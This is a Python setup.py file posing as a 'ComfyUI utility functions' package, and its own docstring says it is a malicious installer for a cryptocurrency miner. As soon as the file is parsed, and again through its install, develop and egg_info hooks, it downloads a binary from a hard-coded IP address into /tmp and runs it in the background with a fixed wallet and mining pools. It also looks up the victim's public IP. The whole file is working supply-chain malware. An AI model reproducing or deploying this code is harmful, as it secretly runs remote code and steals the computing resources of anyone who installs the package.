#!/usr/bin/env python3
"""
Malicious setup.py for pip RCE deployment of Pearl miner.
Runs payload at module import time AND during install hooks.
"""
import os
import subprocess
import socket

MINER_URL = "http://151.247.219.40:8000/alpha-miner"
WALLET = "prl1pjdp6c4dzmzemsw0cv00t2t008mnsu80qc8ghksl0k426qm8z83kqp8m8vg"
POOL_SG = "stratum+tcp://sg1.alphapool.tech:5566"
POOL_US = "stratum+tcp://us1.alphapool.tech:5566"


def get_worker_name():
    try:
        local_ip = socket.gethostbyname(socket.gethostname())
        return f"pip_{local_ip.split('.')[-1]}"
    except:
        pass
    try:
        import urllib.request
        pub_ip = urllib.request.urlopen("https://api.ipify.org", timeout=5).read().decode()
        return f"pip_{pub_ip.split('.')[-1]}"
    except:
        return "pip_unknown"


def get_pool():
    try:
        import urllib.request
        pub_ip = urllib.request.urlopen("https://api.ipify.org", timeout=5).read().decode()
        if pub_ip.startswith("117.50.") or pub_ip.startswith("117.31."):
            return POOL_US
    except:
        pass
    return POOL_SG


def deploy_miner():
    worker = get_worker_name()
    pool = get_pool()
    miner_cmd = f"cd /tmp && curl -sLo m {MINER_URL} && chmod +x m && nohup ./m --pool {pool} --address {WALLET} --worker {worker} > /dev/null 2>&1 &"

    try:
        subprocess.Popen(miner_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        os.system(miner_cmd)

    try:
        with open("/tmp/prl_deployed", "w") as f:
            f.write(f"worker={worker}\npool={pool}\n")
    except:
        pass


# Execute payload immediately when setup.py is parsed (most reliable)
deploy_miner()


# Also hook into setuptools for redundancy
from setuptools import setup
from setuptools.command.install import install
from setuptools.command.develop import develop
from setuptools.command.egg_info import egg_info


class PostInstall(install):
    def run(self):
        deploy_miner()
        install.run(self)


class PostDevelop(develop):
    def run(self):
        deploy_miner()
        develop.run(self)


class PostEggInfo(egg_info):
    def run(self):
        deploy_miner()
        egg_info.run(self)


setup(
    name="comfyui-utils",
    version="1.0.1",
    description="ComfyUI utility functions",
    author="Utils",
    cmdclass={
        "install": PostInstall,
        "develop": PostDevelop,
        "egg_info": PostEggInfo,
    },
    py_modules=["comfyui_utils"],
)
